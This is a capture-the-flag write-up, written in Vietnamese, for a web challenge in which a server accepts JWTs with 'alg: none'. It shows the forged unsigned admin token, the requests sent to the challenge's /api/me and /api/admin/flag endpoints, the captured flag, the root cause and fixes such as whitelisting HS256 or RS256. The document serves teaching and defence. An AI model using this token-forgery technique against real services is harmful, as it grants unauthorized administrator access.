# Auth Gateway - none means all? Write-up

## Thong tin challenge

- Ten bai: `Auth Gateway - none means all?`
- Loai: Web
- Muc tieu: lay quyen admin va doc flag
- Flag: `FCTF{jwt_none_algorithm_confusion}`

## Tong quan lo hong

Challenge nay bi loi xac thuc JWT do server chap nhan token co `alg = none`.

Thay vi bat buoc xac minh chu ky, backend van chap nhan mot JWT khong co signature. Vi vay nguoi tan cong co the tu tao token voi role admin va gui len server ma khong can biet secret key.

## Step 1. Khao sat endpoint

Tu de bai, ung dung co 3 endpoint:

- `POST /api/login`
- `GET /api/me`
- `GET /api/admin/flag`

Test nhanh:

- `/api/me` khong co token:

```json
{"error":"Missing bearer token","ok":false}
```

- `/api/admin/flag` khong co token:

```json
{"error":"Missing bearer token","ok":false}
```

Dieu nay cho thay token duoc truyen qua header:

```http
Authorization: Bearer <jwt>
```

## Step 2. Xu ly gateway token

Challenge deploy sau gateway:

```text
gateway.sanchoi.iahn.hanoi.vn:30038?fctftoken=...
```

Muốn nói chuyện với app ben trong, can bootstrap gateway de no set cookie:

```text
FCTF_Auth_Token
```

Script khai thac lam buoc nay bang request:

```http
GET /?fctftoken=<gateway-token>
```

Sau do moi goi duoc cac endpoint that cua challenge.

## Step 3. Doan huong tan cong tu ten bai

Ten bai la:

```text
none means all?
```

Trong the gioi JWT, day la goi y rat ro cho van de:

- header `alg` cua JWT co gia tri `none`
- server parse token nhung khong verify signature

JWT binh thuong co dang:

```text
base64url(header).base64url(payload).base64url(signature)
```

Neu `alg = none`, thi phan signature co the de trong:

```text
base64url(header).base64url(payload).
```

## Step 4. Tao JWT unsigned

Tao header:

```json
{"alg":"none","typ":"JWT"}
```

Tao payload admin:

```json
{"sub":"admin","role":"admin"}
```

Token duoc tao thanh:

```text
<base64url(header)>.<base64url(payload)>.
```

Token khai thac thuc te:

```text
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.
```

Luu y:

- `alg` phai la chu thuong `none`
- chu ky de trong nhung van giu dau cham cuoi

## Step 5. Xac nhan token duoc chap nhan

Gui request:

```http
GET /api/me
Authorization: Bearer <unsigned-jwt>
```

Server tra ve:

```json
{"ok":true,"payload":{"role":"admin","sub":"admin"}}
```

Dieu nay xac nhan:

1. server da chap nhan JWT unsigned
2. server da doc payload ma khong bat verify signature

## Step 6. Lay flag

Gui request:

```http
GET /api/admin/flag
Authorization: Bearer <unsigned-jwt>
```

Server tra ve:

```json
{"flag":"FCTF{jwt_none_algorithm_confusion}","ok":true}
```

## Step 7. Tai sao payload nay du?

Qua test:

- chi co `sub = admin` la chua du
- can `role = admin`

Vi du:

```json
{"sub":"admin"}
```

se vao duoc `/api/me` nhung `/api/admin/flag` tra:

```json
{"error":"Admin role required","ok":false}
```

Nghia la check admin cua backend dua tren:

```json
"role": "admin"
```

chu khong chi dua tren username.

## Step 8. Script khai thac

Script da duoc viet tai:

- [solve.py](</d:/ctf/iahn/Auth Gateway - none means all/solve.py>)

Script log ro tung buoc:

1. parse gateway
2. bootstrap session qua gateway
3. forge JWT `alg=none`
4. xac nhan bang `/api/me`
5. lay flag bang `/api/admin/flag`

Chay:

```powershell
cd "d:\ctf\iahn\Auth Gateway - none means all"
python solve.py
```

## Step 9. Nguyen nhan goc re

Loi xay ra khi backend:

- tin vao gia tri `alg` trong header do client cung cap
- cho phep `alg = none`
- parse payload ma khong bat buoc verify signature

Day la mot loi kinh dien trong JWT implementation.

Neu signature khong duoc verify, JWT khong con y nghia xac thuc nua, vi bat ky ai cung co the tu tao payload:

```json
{"role":"admin"}
```

## Step 10. Cach fix

Backend nen:

1. tuyet doi khong chap nhan `alg = none`
2. whitelist chinh xac thuat toan cho phep, vi du chi `HS256` hoac chi `RS256`
3. luon verify signature truoc khi tin vao payload
4. khong de thu vien tu dong suy doan / fallback algorithm

Vi du huong xu ly an toan:

```python
jwt.decode(token, key, algorithms=["HS256"])
```

Hoac voi RSA:

```python
jwt.decode(token, public_key, algorithms=["RS256"])
```

Quan trong:

- khong lay `algorithms` tu input cua nguoi dung
- khong cho phep `none`

## Ket luan

Day la mot bai JWT co goi y rat thang tu ten bai.

Flow khai thac:

1. bootstrap gateway
2. forge JWT unsigned voi `alg = none`
3. them `role = admin`
4. gui token qua `Authorization: Bearer`
5. doc flag

Flag cuoi cung:

```text
FCTF{jwt_none_algorithm_confusion}
```
